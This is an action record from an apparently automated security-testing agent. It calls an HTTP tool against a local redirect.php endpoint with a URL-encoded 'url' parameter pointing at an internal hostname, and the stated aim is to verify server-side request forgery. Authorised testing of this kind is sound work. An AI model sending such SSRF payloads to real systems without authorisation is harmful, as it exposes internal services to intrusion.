# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"通过 redirect.php 的 url 参数请求内部服务主机名，验证 SSRF","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"save-packet":true,"timeout":15,"url":"http://127.0.0.1:32927/redirect.php?url=http%3A%2F%2Finternal-service%2F"},"identifier":"ssrf_internal_service"}
```

